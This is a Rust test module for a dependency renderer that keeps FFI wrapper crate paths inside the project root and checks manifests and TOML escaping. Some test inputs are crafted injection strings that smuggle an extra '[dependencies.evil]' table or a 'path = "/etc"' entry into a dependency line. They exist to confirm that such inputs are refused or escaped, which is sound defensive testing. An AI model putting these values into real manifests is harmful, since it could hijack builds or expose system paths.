        let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
        let deps = cargo_dep_lines(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        let deps = deps.expect("jails inside the root");
        assert_eq!(
            deps,
            [format!(
                "engine_wrap = {{ path = {} }}",
                toml_basic_string(text)
            )]
        );
        assert_eq!(
            deps.first().and_then(|line| parsed_path(line)).as_deref(),
            Some(text)
        );
    }

    #[test]
    fn absolute_wrapper_path_inside_the_root_is_accepted() {
        let (project, canonical) = scratch_project("abs-ok");
        let text = canonical.to_str().expect("utf-8 temp path").to_owned();
        let pkg = wrapper_pkg(&text).expect("decodes");
        let deps = cargo_dep_lines(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        assert_eq!(
            deps.expect("jails inside the root"),
            [format!(
                "engine_wrap = {{ path = {} }}",
                toml_basic_string(&text)
            )]
        );
    }

    #[test]
    fn absolute_wrapper_path_outside_the_root_is_refused() {
        let (project, _) = scratch_project("abs-out");
        let (elsewhere, outside) = scratch_project("abs-out-elsewhere");
        let pkg = wrapper_pkg(outside.to_str().expect("utf-8 temp path")).expect("decodes");
        let r = cargo_dep_lines(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        let _ = std::fs::remove_dir_all(&elsewhere);
        assert!(
            matches!(
                jail_defect(&r),
                Some(crate::diag::WireDefect::WrapperPathOutsideRoot { .. })
            ),
            "{r:?}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn symlinked_wrapper_dir_escaping_the_root_is_refused() {
        let (project, _) = scratch_project("symlink");
        let (elsewhere, outside) = scratch_project("symlink-elsewhere");
        std::os::unix::fs::symlink(&outside, project.join("wrappers/link")).expect("symlink");
        let pkg = wrapper_pkg("wrappers/link").expect("decodes");
        let r = cargo_dep_lines(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        let _ = std::fs::remove_dir_all(&elsewhere);
        assert!(
            matches!(
                jail_defect(&r),
                Some(crate::diag::WireDefect::WrapperPathOutsideRoot { .. })
            ),
            "{r:?}"
        );
    }

    #[test]
    fn missing_wrapper_dir_is_refused() {
        let (project, _) = scratch_project("missing");
        let pkg = wrapper_pkg("wrappers/gone").expect("decodes");
        let r = cargo_dep_lines(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        assert!(
            matches!(
                jail_defect(&r),
                Some(crate::diag::WireDefect::WrapperPathUnresolvable { .. })
            ),
            "{r:?}"
        );
    }

    #[test]
    fn wrapper_path_naming_a_file_is_refused() {
        let (project, _) = scratch_project("file");
        std::fs::write(project.join("wrappers/engine/lib.rs"), "").expect("scratch file");
        let pkg = wrapper_pkg("wrappers/engine/lib.rs").expect("decodes");
        let r = cargo_dep_lines(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        assert!(
            matches!(
                jail_defect(&r),
                Some(crate::diag::WireDefect::WrapperPathUnresolvable { .. })
            ),
            "{r:?}"
        );
    }

    #[test]
    fn unanchored_cache_root_refuses_to_jail() {
        let (project, _) = scratch_project("unanchored");
        let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
        let cache = FfiCache {
            root: project.clone(),
        };
        let r = cargo_dep_lines(&pkg, &cache);
        let _ = std::fs::remove_dir_all(&project);
        assert!(
            matches!(
                jail_defect(&r),
                Some(crate::diag::WireDefect::CacheRootUnanchored { .. })
            ),
            "{r:?}"
        );
    }

    #[test]
    fn cache_project_root_strips_the_cache_suffix() {
        let cache = FfiCache::at_project_root(Path::new("/srv/app"));
        assert_eq!(cache.project_root().ok(), Some(Path::new("/srv/app")));
        let here = FfiCache::at_project_root(Path::new(""));
        assert_eq!(here.project_root().ok(), Some(Path::new(".")));
    }

    /// Any line outside the exact registry-pin grammar — a `path` line in any
    /// spelling, a split key, an injected newline — is refused as a typed
    /// legacy line rather than read as a pin.
    #[test]
    fn off_grammar_dep_line_is_refused() {
        for (i, line) in [
            "engine_wrap = { path = \"/etc\" }",
            "engine_wrap = {path=\"/etc\"}",
            "engine_wrap = { path\t= \"/etc\" }",
            "semver = { version = \"=1.0.0\", path = \"/etc\" }",
            "semver\n[dependencies.evil] = \"=1.0.0\"",
            "semver = \"=1.0.0\"\nevil = { path = \"/etc\" }",
            "semver = \"=\"",
            "semver = \"1.0.0\"",
            "semver  = \"=1.0.0\"",
            "semver = { version = \"=1.0.0\", features = [] }",
            "semver = { version = \"=1.0.0\", features = [\"a\",\"b\"] }",
        ]
        .into_iter()
        .enumerate()
        {
            let r = CargoDep::parse_registry_line(line);
            assert!(
                matches!(
                    &r,
                    Err(crate::diag::WireDefect::LegacyDependencyLine { got }) if got == line
                ),
                "line {i}: {line:?} must be refused as a typed legacy line: {r:?}"
            );
        }
    }

    /// A `path` line is outside the registry-pin grammar and is refused with
    /// the typed legacy-line defect carrying the line verbatim.
    #[test]
    fn parse_registry_line_refuses_a_path_line_typed() {
        let line = "engine_wrap = { path = \"/etc\" }";
        assert_eq!(
            CargoDep::parse_registry_line(line),
            Err(crate::diag::WireDefect::LegacyDependencyLine {
                got: line.to_owned()
            })
        );
    }

    /// A line in the exact rendered grammar parses as a typed registry pin.
    #[test]
    fn registry_lines_parse_typed() {
        let lines = [
            "semver = \"=1.0.0\"",
            "serde = { version = \"=1.0.200\", features = [\"derive\", \"std\"] }",
        ];
        let deps: Vec<CargoDep> = lines
            .iter()
            .map(|line| CargoDep::parse_registry_line(line).expect("exact registry line"))
            .collect();
        let rendered: Vec<String> = deps.iter().map(CargoDep::render).collect();
        assert_eq!(rendered, lines);
        assert!(deps.iter().all(|d| matches!(d, CargoDep::Registry { .. })));
    }

    /// Every line the renderer emits for a registry pin parses back to the
    /// same typed value.
    #[test]
    fn rendered_registry_line_round_trips() {
        let lines = cargo_deps(&semver_pkg(), &registry_cache()).expect("renders");
        assert!(!lines.is_empty());
        for dep in lines {
            assert_eq!(
                CargoDep::parse_registry_line(&dep.render()).ok(),
                Some(dep.clone()),
                "{dep:?}"
            );
        }
    }

    /// Every string, whatever it holds, round-trips through the TOML basic
    /// string renderer as exactly one value.
    #[test]
    fn toml_basic_string_round_trips() {
        for text in [
            "plain",
            "quote\"inside",
            "back\\slash",
            "new\nline",
            "c++/proj/\u{c1}rea",
            "\u{1}\u{7f}\u{85}\t\r\u{8}\u{c}",
            "\"\n[dependencies.evil]\npath = \"/etc\"\n\"",
            "",
        ] {
            let doc = format!("x = {}", toml_basic_string(text));
            let table: toml::Table = toml::from_str(&doc).expect("renders valid TOML");
            assert_eq!(table.len(), 1, "{doc:?} must hold one key");
            assert_eq!(
                table.get("x").and_then(toml::Value::as_str),
                Some(text),
                "{doc:?}"
            );
        }
    }

    /// A wrapper crate under a root whose name carries `+` or a non-ASCII
    /// letter renders a `path` that parses back to the canonical directory.
    #[test]
    fn wrapper_dir_under_a_plus_or_non_ascii_root_renders() {
        for name in ["plus+root", "\u{c1}rea"] {
            let (project, canonical) = scratch_project(name);
            let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
            let r = cargo_dep_lines(&pkg, &FfiCache::at_project_root(&project));
            let deps = r.expect("jails inside the root");
            let path = deps.first().and_then(|line| parsed_path(line));
            let back = path.as_deref().and_then(|p| std::fs::canonicalize(p).ok());
            let _ = std::fs::remove_dir_all(&project);
            assert!(
                path.as_deref()
                    .is_some_and(|p| p.contains(name) && !p.starts_with("\\\\?\\")),
                "{deps:?}"
            );
            assert_eq!(back, Some(canonical), "{deps:?}");
        }
    }

    /// A root whose name carries a quote or a backslash renders an escaped
    /// `path` that parses back to exactly the canonical directory.
    #[cfg(unix)]
    #[test]
    fn wrapper_dir_under_a_quote_or_backslash_root_renders_escaped() {
        for name in ["quote\"root", "back\\slash"] {
            let (project, canonical) = scratch_project(name);
            let text = canonical.to_str().expect("utf-8 temp path").to_owned();
            let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
            let r = cargo_dep_lines(&pkg, &FfiCache::at_project_root(&project));
            let _ = std::fs::remove_dir_all(&project);
            let deps = r.expect("jails inside the root");
            assert_eq!(
                deps.first().and_then(|line| parsed_path(line)),
                Some(text),
                "{deps:?}"
            );
        }
    }

    /// A root whose name carries a control character has no renderable
    /// `path` value and is refused.
    #[cfg(unix)]
    #[test]
    fn wrapper_dir_under_a_control_char_root_is_unrenderable() {
        let (project, _) = scratch_project("new\nline");
        let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
        let r = cargo_deps(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        assert!(
            matches!(
                jail_defect(&r),
                Some(crate::diag::WireDefect::WrapperPathUnrenderable { canonical, .. })
                    if canonical.contains("new\nline")
            ),
            "{r:?}"
        );
    }

    /// On Windows the verbatim drive prefix is stripped through the typed
    /// conversion, and the rendered path resolves to the canonical directory.
    #[cfg(windows)]
    #[test]
    fn wrapper_crate_renders_a_plain_drive_path_on_windows() {
        let (project, canonical) = scratch_project("windows");
        let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
        let r = cargo_dep_lines(&pkg, &FfiCache::at_project_root(&project));
        let deps = r.expect("jails inside the root");
        let path = deps.first().and_then(|line| parsed_path(line));
        let back = path.as_deref().and_then(|p| std::fs::canonicalize(p).ok());
        let _ = std::fs::remove_dir_all(&project);
        assert!(
            path.as_deref().is_some_and(|p| !p.starts_with("\\\\?\\")),
            "{deps:?}"
        );
        assert_eq!(back, Some(canonical));
    }

    /// A wrapper directory with no `Cargo.toml` is refused at the jail.
    #[test]
    fn wrapper_dir_without_a_manifest_is_refused() {
        let (project, canonical) = scratch_project("no-manifest");
        std::fs::remove_file(canonical.join("Cargo.toml")).expect("remove manifest");
        let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
        let r = cargo_deps(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        assert!(
            matches!(
                manifest_defect(&r),
                Some(crate::diag::WrapperManifestDefect::Unreadable { .. })
            ),
            "{r:?}"
        );
    }

    /// A symlinked `Cargo.toml` is refused rather than followed.
    #[cfg(unix)]
    #[test]
    fn wrapper_manifest_symlink_is_refused() {
        let (project, canonical) = scratch_project("manifest-link");
        std::fs::write(project.join("real.toml"), ENGINE_MANIFEST).expect("scratch file");
        std::fs::remove_file(canonical.join("Cargo.toml")).expect("remove manifest");
        std::os::unix::fs::symlink(project.join("real.toml"), canonical.join("Cargo.toml"))
            .expect("symlink");
        let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
        let r = cargo_deps(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        assert_eq!(
            manifest_defect(&r),
            Some(&crate::diag::WrapperManifestDefect::NotRegularFile),
            "{r:?}"
        );
    }

    /// A directory named `Cargo.toml` is not a regular file and is refused.
    #[cfg(unix)]
    #[test]
    fn wrapper_manifest_directory_is_refused() {
        let (project, canonical) = scratch_project("manifest-dir");
        std::fs::remove_file(canonical.join("Cargo.toml")).expect("remove manifest");
        std::fs::create_dir(canonical.join("Cargo.toml")).expect("manifest dir");
        let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
        let r = cargo_deps(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        assert_eq!(
            manifest_defect(&r),
            Some(&crate::diag::WrapperManifestDefect::NotRegularFile),
            "{r:?}"
        );
    }

    /// A manifest one byte past the ceiling is refused; one at it loads.
    #[test]
    fn wrapper_manifest_past_the_ceiling_is_refused() {
        let limit = usize::try_from(crate::pkginfo::WRAPPER_MANIFEST_LIMIT).expect("fits");
        let pad = |len: usize| {
            let mut bytes = ENGINE_MANIFEST.as_bytes().to_vec();
            bytes.push(b'#');
            bytes.resize(len, b'x');
            bytes
        };
        let over = load_with_manifest("manifest-over", &pad(limit + 1));
        assert_eq!(
            manifest_defect(&over),
            Some(&crate::diag::WrapperManifestDefect::Oversized {
                limit: crate::pkginfo::WRAPPER_MANIFEST_LIMIT
            }),
            "{over:?}"
        );
        let at = load_with_manifest("manifest-at", &pad(limit));
        assert!(at.is_ok(), "{at:?}");
    }

    /// A manifest that is not UTF-8 TOML with a string `[package] name` is
    /// refused as invalid.
    #[test]
    fn wrapper_manifest_without_a_string_package_name_is_refused() {
        for (i, manifest) in [
            b"[lib]\nname = \"engine_wrap\"\n".as_slice(),
            b"[package]\nname = { workspace = true }\n".as_slice(),
            b"[package]\nversion = \"0.1.0\"\n".as_slice(),
            b"[package\nname = \"engine_wrap\"\n".as_slice(),
            b"[package]\nname = \"engine_wrap\"\nname = \"other\"\n".as_slice(),
            b"[package]\nname = \"engine\xff_wrap\"\n".as_slice(),
        ]
        .into_iter()
        .enumerate()
        {
            let r = load_with_manifest(&format!("manifest-invalid-{i}"), manifest);
            assert!(
                matches!(
                    manifest_defect(&r),
                    Some(crate::diag::WrapperManifestDefect::Invalid { .. })
                ),
                "{:?}: {r:?}",
                String::from_utf8_lossy(manifest)
            );
        }
    }

    /// A `[package] name` outside the dependency-key charset is refused.
    #[test]
    fn wrapper_manifest_with_an_illegal_package_name_is_refused() {
        let r = load_with_manifest("manifest-illegal", b"[package]\nname = \"9lives\"\n");
        assert_eq!(
            manifest_defect(&r),
            Some(&crate::diag::WrapperManifestDefect::PackageNameIllegal {
                found: "9lives".to_owned()
            }),
            "{r:?}"
        );
    }

    /// A `[package] name` other than the installed package's name is refused,
    /// so the dependency key and the crate cargo finds cannot disagree.
    #[test]
    fn wrapper_manifest_naming_another_package_is_refused() {
        let r = load_with_manifest("manifest-mismatch", b"[package]\nname = \"other_wrap\"\n");
        assert_eq!(
            manifest_defect(&r),
            Some(&crate::diag::WrapperManifestDefect::PackageNameMismatch {
                expected: "engine_wrap".to_owned(),
                found: "other_wrap".to_owned()
            }),
            "{r:?}"
        );
    }

    /// A wrapper crate's typed entry carries the jailed directory and renders
    /// the one `path` line.
    #[test]
    fn wrapper_crate_yields_a_typed_path_entry() {
        let (project, canonical) = scratch_project("typed");
        let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
        let r = cargo_deps(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        let deps = r.expect("jails inside the root");
        assert!(
            matches!(deps.as_slice(), [CargoDep::Wrapper { .. }]),
            "expected one wrapper entry: {deps:?}"
        );
        let [dep] = deps.as_slice() else {
            return;
        };
        let CargoDep::Wrapper { dir, features } = dep else {
            return;
        };
        assert_eq!(dep.name().as_str(), "engine_wrap");
        assert_eq!(dir.package().as_str(), "engine_wrap");
        assert_eq!(Some(dir.as_str()), canonical.to_str());
        assert!(features.is_empty());
    }
}
